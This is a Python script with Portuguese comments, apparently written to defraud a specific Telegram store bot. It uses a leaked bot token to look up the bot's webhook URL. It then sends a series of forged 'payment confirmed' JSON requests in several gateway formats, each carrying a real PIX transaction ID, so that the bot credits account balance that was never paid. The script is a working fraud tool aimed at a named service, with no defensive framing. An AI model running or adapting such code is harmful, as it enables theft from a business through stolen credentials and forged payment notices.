"""
Acha o webhook do bot e tenta forjar um aviso de "pago".

PRECISA DO TOKEN DO BOT (@MagicStorePr3mium_bot). O token NÃO sai do
Telegram para usuário comum — tem que vazar (GitHub, grupos, admin).

Uso:
    python webhook_hack.py
        -> pede o token e consulta getWebhookInfo (mostra a URL do servidor)

    python webhook_hack.py --forjar PIX20261222RGSCX49LBQ182422 --valor 10
        -> manda um POST de "pagamento confirmado" no webhook com formato
           Pagsmile (tenta um lote de variações de campo: a primeira que
           o servidor aceitar já credita o saldo)

O ID da transação sai do /pix: ex. "PIX20261222RGSCX49LBQ182422".
"""
import json
import sys
import urllib.request
import urllib.parse


def pedir_token():
    try:
        with open("token.txt", encoding="utf-8") as f:
            return f.read().strip()
    except FileNotFoundError:
        pass
    t = input("Cole o TOKEN do bot (vai ficar em token.txt): ").strip()
    with open("token.txt", "w", encoding="utf-8") as f:
        f.write(t)
    return t


def tg(token, method):
    url = f"https://api.telegram.org/bot{token}/{method}"
    with urllib.request.urlopen(url, timeout=20) as r:
        return json.load(r)


def main():
    args = sys.argv[1:]
    token = pedir_token()

    info = tg(token, "getWebhookInfo")
    print(json.dumps(info, ensure_ascii=False, indent=2))
    if not info.get("ok"):
        print("Token inválido? Veja a resposta acima.")
        return
    url = info["result"].get("url")
    print(f"\nURL DO WEBHOOK: {url or '(vazio — bot sem webhook)'}")

    if "--forjar" not in args:
        return
    i = args.index("--forjar")
    txid = args[i + 1]
    valor = float(args[args.index("--valor") + 1]) if "--valor" in args else 10.0
    if not url:
        print("Sem webhook registrado — forjar POST direto não é possível.")
        return

    # Variações de payload: formatos comuns de gateway de pagamento.
    payloads = [
        {"status": "paid", "reference": txid, "amount": valor},
        {"status": "PAID", "reference": txid, "amount": valor},
        {"id": txid, "status": "paid", "amount": valor},
        {"transaction_id": txid, "status": "PAID", "paid_value": valor},
        {"data": {"id": txid, "status": "PAID", "amount": valor}},
        {"reference": txid, "status": "CONFIRMED", "value": valor},
    ]
    for p in payloads:
        body = json.dumps(p).encode()
        req = urllib.request.Request(
            url, data=body, headers={"Content-Type": "application/json"}
        )
        try:
            with urllib.request.urlopen(req, timeout=20) as r:
                print(f"POST {p} -> {r.status} {r.read()[:200]}")
        except Exception as e:  # noqa: BLE001
            print(f"POST {p} -> ERRO: {e}")
    print("\nAgora confira o saldo: mande /start ao bot e abra '💎 Seu Perfil'.")


if __name__ == "__main__":
    main()
